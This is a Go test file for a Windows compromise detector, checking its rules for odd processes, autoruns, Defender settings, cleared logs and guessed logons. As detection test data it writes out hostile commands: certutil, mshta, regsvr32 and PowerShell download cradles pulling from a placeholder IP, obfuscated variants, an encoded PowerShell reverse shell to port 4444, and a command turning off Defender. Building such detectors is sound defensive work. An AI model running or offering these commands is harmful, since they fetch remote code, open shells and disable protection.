package checks

import (
	"encoding/base64"
	"os"
	"strings"
	"testing"
	"time"
	"unicode/utf16"

	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/transport"
)

func encoded(s string) string {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = append(b, byte(u), byte(u>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

// Real hosts give only what is really odd about them: GitHub tells Defender to
// skip whole drives, turns it off on servers, and clears the logs of its image.
func TestWindowsChecksOnRealHosts(t *testing.T) {
	for _, name := range []string{"server2022", "win11"} {
		data, err := os.ReadFile("../../testdata/facts/windows_" + name + ".txt")
		if err != nil {
			t.Fatal(err)
		}
		w, _ := collect.WindowsFacts(transport.ParseWindowsSession(data))
		for _, f := range RunAll(collect.Facts{Windows: w, CollectedAt: time.Date(2026, 12, 27, 12, 0, 0, 0, time.UTC)}) {
			if f.CheckID != "W10" && f.CheckID != "W11" {
				t.Errorf("%s: %s %s %v", name, f.CheckID, f.Title, f.Evidence)
			}
		}
	}
}

func TestWindowsRisk(t *testing.T) {
	for cmd, bad := range map[string]bool{
		`C:\Windows\System32\svchost.exe -k netsvcs -p`:                                    false,
		`"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window`:      false,
		`C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe /c`:           false,
		`%localappdata%\Microsoft\OneDrive\OneDrive.exe /background`:                       false,
		`C:\Users\ann\AppData\Local\Discord\Update.exe --processStart Discord.exe`:         false,
		`cmd.exe /c del /q C:\Windows\Temp\*.tmp`:                                          false,
		`cmd.exe /c C:\Backup\run.bat > C:\Temp\backup.log 2>&1`:                           false,
		`powershell.exe -ExecutionPolicy Bypass -File C:\Scripts\clean.ps1`:                false,
		`powershell.exe -NoProfile -WindowStyle Hidden -File "C:\Program Files\App\x.ps1"`: false,
		`rundll32.exe C:\Windows\system32\shell32.dll,Control_RunDLL`:                      false,
		`C:\ProgramData\GitHub\HostedComputeAgent\hosted-compute-agent`:                    false,
		`%SystemRoot%\System32\msiexec.exe /V`:                                             false,
		`"%systemroot%\system32\wscript.exe" C:\Windows\System32\CalendarSync.vbs`:         false,
		``:                                       false,
		`C:\Users\Public\svc.exe`:                true,
		`"C:\Windows\Temp\a b.exe" -x`:           true,
		`%TEMP%\x.exe`:                           true,
		`C:\ProgramData\x.exe`:                   true,
		`\\10.0.0.5\share\a.exe`:                 true,
		`cmd.exe /c start C:\Users\Public\a.bat`: true,
		`wscript.exe "C:\Users\ann\AppData\Local\Temp\x.vbs"`:                               true,
		`rundll32.exe C:\Users\Public\x.dll,Start`:                                          true,
		`regsvr32 /s /n /u /i:http://1.2.3.4/a.sct scrobj.dll`:                              true,
		`mshta http://1.2.3.4/a.hta`:                                                        true,
		`certutil -urlcache -f http://1.2.3.4/a.exe a.exe`:                                  true,
		`cmd /c c^ert^util -url^cache -f http://1.2.3.4/a a`:                                true,
		`bitsadmin /transfer x http://1.2.3.4/a.exe C:\a.exe`:                               true,
		`powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('x')"`: true,
		`powershell -c "I` + "`" + `EX(i` + "`" + `wr http://x)"`:                           true,
		`powershell.exe -enc ` + encoded("Get-Date; Get-Date"):                              true,
		`cmd /c powershell Set-MpPreference -DisableRealtimeMonitoring $true`:               true,
	} {
		if why := winRisk(cmd); (why != "") != bad {
			t.Errorf("%s: %q", cmd, why)
		}
	}
}

func TestDecodedPowerShell(t *testing.T) {
	cmd := "powershell.exe -NoP -e " + encoded("$c=New-Object System.Net.Sockets.TCPClient('10.0.0.1',4444)")
	if why, bad := psRisk(cmd); !bad || !strings.Contains(why, "network") {
		t.Errorf("%q %v", why, bad)
	}
	if why, bad := psRisk("powershell -EncodedCommand " + encoded("Get-Service")); why == "" || bad {
		t.Errorf("%q %v", why, bad)
	}
	for _, s := range []string{"powershell -e", "powershell -enc !!!!", "powershell -enc AAAAAAAAAAAAAAAAA", "powershell -ExecutionPolicy RemoteSigned-Long-Text"} {
		if got := decodeEncoded(s); strings.Contains(got, "\x00\x00\x00\x00\x00\x00\x00\x00\x00") {
			t.Errorf("%q: %q", s, got)
		}
	}
}

func TestWindowsChecks(t *testing.T) {
	now := time.Date(2026, 12, 27, 12, 0, 0, 0, time.UTC)
	const sys = `C:\Windows\System32\`
	proc := func(pid, ppid int, path, cmd string) collect.WinProcess {
		return collect.WinProcess{PID: pid, PPID: ppid, Path: path, Name: path[strings.LastIndexByte(path, '\\')+1:], Cmdline: cmd, User: "u"}
	}
	prog := func(path, status string) collect.WinProgram {
		return collect.WinProgram{Path: path, WinSignature: collect.WinSignature{Status: status, Signer: "CN=Acme Inc, O=Acme"}}
	}
	run := func(key, name, value, kind string) *collect.Windows {
		return &collect.Windows{Autoruns: []collect.WinAutorun{{Kind: kind, Key: key, Name: name, Value: value}}}
	}
	guess := func(n int, addr, tried, user string, typ int, method string) *collect.Windows {
		w := &collect.Windows{Admins: []collect.WinMember{{Name: `HOST\Boss`}}}
		// The newest comes first, as Windows lists them.
		w.Logons = append(w.Logons, collect.WinLogon{Time: now, Type: typ, User: user, Address: addr, Method: method, Program: "sshd"})
		for i := range n {
			w.Logons = append(w.Logons, collect.WinLogon{Time: now.Add(-time.Duration(i+1) * time.Minute), Failed: true, Type: 3, User: tried, Address: addr})
		}
		return w
	}
	defender := func(p collect.WinProtection) *collect.Windows {
		p.Defender = true
		return &collect.Windows{Protection: &p}
	}
	const winlogon = `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`
	const ifeo = `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\`

	for _, tc := range []struct {
		name string
		w    *collect.Windows
		want string // "ID severity", or "" for nothing
	}{
		{"unsigned in public", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\Users\Public\a.exe`, "a")}, Programs: []collect.WinProgram{prog(`C:\Users\Public\a.exe`, "NotSigned")}}, "W1 high"},
		{"signed in temp", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\Users\ann\AppData\Local\Temp\setup.exe`, "a")}, Programs: []collect.WinProgram{prog(`C:\Users\ann\AppData\Local\Temp\setup.exe`, "Valid")}}, "W1 medium"},
		{"installed", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\Program Files\A\a.exe`, "a")}}, ""},
		{"svchost elsewhere", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\ProgramData\x\svchost.exe`, "a")}}, "W2 critical"},
		{"svchost at home", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\WINDOWS\system32\svchost.exe`, "a")}}, ""},
		{"no path", &collect.Windows{Processes: []collect.WinProcess{{PID: 9, Name: "csrss.exe"}, {PID: 4, Name: "System"}}}, ""},
		{"explorer", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\Windows\explorer.exe`, "a")}}, ""},
		{"look-alike", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, sys+`svch0st.exe`, "a")}}, "W2 critical"},
		{"web shell", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, sys+`inetsrv\w3wp.exe`, "w"), proc(6, 5, sys+"cmd.exe", "cmd /c whoami")}}, "W3 high"},
		{"macro", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`, "w"), proc(6, 5, sys+"cmd.exe", "cmd")}}, "W3 high"},
		{"build server", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\Program Files\Java\bin\java.exe`, "w"), proc(6, 5, sys+"cmd.exe", "cmd")}}, "W3 medium"},
		{"desktop shell", &collect.Windows{Processes: []collect.WinProcess{proc(5, 0, `C:\Windows\explorer.exe`, "w"), proc(6, 5, sys+"cmd.exe", "cmd")}}, ""},
		{"download", &collect.Windows{Processes: []collect.WinProcess{proc(6, 0, sys+`WindowsPowerShell\v1.0\powershell.exe`, "powershell iex(iwr http://x)")}}, "W4 high"},
		{"encoded", &collect.Windows{Processes: []collect.WinProcess{proc(6, 0, sys+`WindowsPowerShell\v1.0\powershell.exe`, "powershell -enc "+encoded("Get-Service"))}}, "W4 medium"},
		{"wmi command", &collect.Windows{WMI: []collect.WinConsumer{{Class: "CommandLineEventConsumer", Name: "x", Runs: "a.exe", Events: []string{"q"}}}}, "W5 critical"},
		{"wmi unbound", &collect.Windows{WMI: []collect.WinConsumer{{Class: "ActiveScriptEventConsumer", Name: "x", Runs: "a"}}}, "W5 high"},
		{"wmi stock", &collect.Windows{WMI: []collect.WinConsumer{{Class: "NTEventLogEventConsumer", Name: "SCM Event Log Consumer"}}}, ""},
		{"task", &collect.Windows{Tasks: []collect.WinTask{{Path: `\u`, Actions: []collect.WinAction{{Program: `C:\Users\Public\a.exe`}}}}}, "W6 high"},
		{"task off", &collect.Windows{Tasks: []collect.WinTask{{Path: `\u`, Disabled: true, Actions: []collect.WinAction{{Program: `C:\Users\Public\a.exe`}}}}}, "W6 medium"},
		{"task encoded", &collect.Windows{Tasks: []collect.WinTask{{Path: `\u`, Actions: []collect.WinAction{{Program: "powershell.exe", Args: "-enc " + encoded("Get-Service")}}}}}, "W6 medium"},
		{"task class", &collect.Windows{Tasks: []collect.WinTask{{Path: `\u`, Actions: []collect.WinAction{{Class: "{1}"}}}}}, ""},
		{"service shell", &collect.Windows{Services: []collect.WinService{{Name: "s", Start: "Auto", Command: `C:\Windows\system32\cmd.exe /c x`}}}, "W7 high"},
		{"service library", &collect.Windows{Services: []collect.WinService{{Name: "s", Start: "Auto", Command: sys + "svchost.exe -k x", Library: sys + "x.dll"}}, Programs: []collect.WinProgram{prog(sys+"X.dll", "NotSigned")}}, "W7 high"},
		{"service good library", &collect.Windows{Services: []collect.WinService{{Name: "s", Start: "Auto", Command: sys + "svchost.exe -k x", Library: `%SystemRoot%\System32\x.dll`}}, Programs: []collect.WinProgram{prog(sys+"x.dll", "Valid")}}, ""},
		{"service unknown library", &collect.Windows{Services: []collect.WinService{{Name: "s", Start: "Auto", Command: sys + "svchost.exe -k x", Library: sys + "x.dll"}}}, ""},
		{"run key", run(`HKU\S\Run`, "x", `C:\Users\Public\a.exe`, "run"), "W8 high"},
		{"run key ordinary", run(`HKU\S\Run`, "x", `"C:\Users\a\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`, "run"), ""},
		{"startup script", &collect.Windows{Startup: []collect.WinFile{{Path: `C:\ProgramData\S\Startup\a.vbs`}}}, "W8 high"},
		{"startup batch", &collect.Windows{Startup: []collect.WinFile{{Path: `C:\ProgramData\S\Startup\a.bat`}}}, "W8 medium"},
		{"startup shortcut", &collect.Windows{Startup: []collect.WinFile{{Path: `C:\ProgramData\S\Startup\a.lnk`}}}, ""},
		{"shell", run(winlogon, "Shell", `explorer.exe, C:\a.exe`, "winlogon"), "W9 high"},
		{"userinit", run(winlogon, "Userinit", sys+`userinit.exe,C:\a.exe`, "winlogon"), "W9 high"},
		{"stock userinit", run(winlogon, "Userinit", sys+"userinit.exe,", "winlogon"), ""},
		{"sticky keys", run(ifeo+"sethc.exe", "Debugger", sys+"cmd.exe", "ifeo"), "W9 critical"},
		{"sticky keys, shown twice", &collect.Windows{Autoruns: []collect.WinAutorun{{Kind: "ifeo", Key: ifeo + "sethc.exe", Name: "Debugger", Value: "x.exe"},
			{Kind: "ifeo", Key: strings.Replace(ifeo, `SOFTWARE\`, `SOFTWARE\WOW6432Node\`, 1) + "sethc.exe", Name: "Debugger", Value: "x.exe"}}}, "W9 critical"},
		{"process explorer", run(ifeo+"taskmgr.exe", "Debugger", `"C:\TOOLS\PROCEXP64.EXE"`, "ifeo"), "W9 low"},
		{"appinit off", run("k", "AppInit_DLLs", `C:\a.dll`, "appinit"), "W9 medium"},
		{"defender off", defender(collect.WinProtection{Mode: "Normal"}), "W10 high"},
		{"other antivirus", defender(collect.WinProtection{Mode: "Not running", Other: []string{"Acme"}, Exclusions: []string{`Path: C:\`}}), ""},
		{"wide", defender(collect.WinProtection{RealTime: true, Exclusions: []string{`Path: C:\`}}), "W10 high"},
		{"wide type", defender(collect.WinProtection{RealTime: true, Exclusions: []string{`Extension: .exe`}}), "W10 high"},
		{"narrow", defender(collect.WinProtection{RealTime: true, Exclusions: []string{`Path: D:\SQL\Data`, "Extension: mdf", `Process: C:\Program Files\Microsoft SQL Server\sqlservr.exe`}}), ""},
		{"protection not read", &collect.Windows{Protection: &collect.WinProtection{}}, ""},
		{"cleared", &collect.Windows{Cleared: []collect.WinCleared{{Log: "Security", Time: now, User: "x"}, {Log: "System", Time: now, User: "x"}}}, "W11 high"},
		{"cleared long ago", &collect.Windows{Cleared: []collect.WinCleared{{Log: "Security", Time: now.AddDate(0, -2, 0), User: "x"}}}, "W11 medium"},
		{"cleared another", &collect.Windows{Cleared: []collect.WinCleared{{Log: "Setup", Time: now, User: "x"}}}, ""},
		{"guessed admin", guess(12, "203.0.113.9", "Boss", "Boss", 10, ""), "W12 critical"},
		{"guessed ssh", guess(12, "203.0.113.9", "ann", "ann", 0, "password"), "W12 high"},
		{"saved password", guess(12, "10.0.0.9", "ann", "ann", 3, ""), "W12 medium"},
		{"few", guess(9, "203.0.113.9", "ann", "ann", 3, ""), ""},
		{"with a key", guess(12, "203.0.113.9", "ann", "ann", 0, "publickey"), ""},
		{"computer account", guess(12, "10.0.0.9", "ann", "PC$", 3, ""), ""},
		{"driver", &collect.Windows{Drivers: []collect.WinDriver{{Name: "d", Running: true, Path: sys + `drivers\d.sys`, WinSignature: collect.WinSignature{Status: "NotSigned"}}}}, "W13 high"},
		{"driver unknown", &collect.Windows{Drivers: []collect.WinDriver{{Name: "d", Running: true, Path: sys + `drivers\d.sys`, WinSignature: collect.WinSignature{Status: "UnknownError"}}}}, ""},
		{"signed driver in temp", &collect.Windows{Drivers: []collect.WinDriver{{Name: "d", Running: true, Path: `\??\C:\Windows\Temp\d.sys`, WinSignature: collect.WinSignature{Status: "Valid"}}}}, "W13 high"},
		{"remote shell", &collect.Windows{Processes: []collect.WinProcess{proc(6, 0, sys+"cmd.exe", "cmd")}, Sockets: []collect.WinSocket{{Connected: true, RemoteAddr: "10.0.0.7", RemotePort: 4444, PID: 6}}}, "W14 high"},
		{"powershell to the web", &collect.Windows{Processes: []collect.WinProcess{proc(6, 0, sys+"powershell.exe", "powershell")}, Sockets: []collect.WinSocket{{Connected: true, RemoteAddr: "203.0.113.7", RemotePort: 443, PID: 6}}}, ""},
		{"powershell elsewhere", &collect.Windows{Processes: []collect.WinProcess{proc(6, 0, sys+"powershell.exe", "powershell")}, Sockets: []collect.WinSocket{{Connected: true, RemoteAddr: "203.0.113.7", RemotePort: 4444, PID: 6}}}, "W14 high"},
	} {
		var got []string
		for _, f := range RunAll(collect.Facts{Windows: tc.w, CollectedAt: now}) {
			got = append(got, f.CheckID+" "+string(f.Severity))
			if f.Key == "" || f.Technique == "" || f.Title == "" || f.Detail == "" || len(f.Evidence) == 0 || strings.Contains(f.Title+f.Detail, "\u2014") {
				t.Errorf("%s: incomplete %+v", tc.name, f)
			}
		}
		if s := strings.Join(got, ", "); s != tc.want {
			t.Errorf("%s: got %q, want %q", tc.name, s, tc.want)
		}
	}
}
